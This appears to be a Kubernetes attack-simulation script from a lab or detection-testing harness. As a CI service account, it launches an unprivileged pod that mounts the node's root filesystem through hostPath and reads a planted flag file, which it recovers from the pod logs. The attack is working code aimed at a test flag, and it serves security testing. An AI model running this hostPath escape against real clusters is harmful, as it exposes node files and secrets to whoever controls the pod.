#!/usr/bin/env bash
# S3 / variant A: mount hostPath / into an unprivileged pod; the pod's command
# reads the node flag; attacker collects it from the logs.
SCENARIO="s3-hostpath"; VARIANT="a"; NS="build"; SA="ci"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sh", "-c", "cat /host/node-secret-s3.txt"]
    volumeMounts:
    - {name: host, mountPath: /host, readOnly: true}
  volumes:
  - name: host
    hostPath: {path: /, type: Directory}
EOF
for _ in $(seq 30); do p=$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true); [[ "$p" == Succeeded || "$p" == Running ]] && break; sleep 2; done
FLAG=$(k logs "$POD" 2>/dev/null || true)
END=$(ts)

[[ "$FLAG" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$FLAG'"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
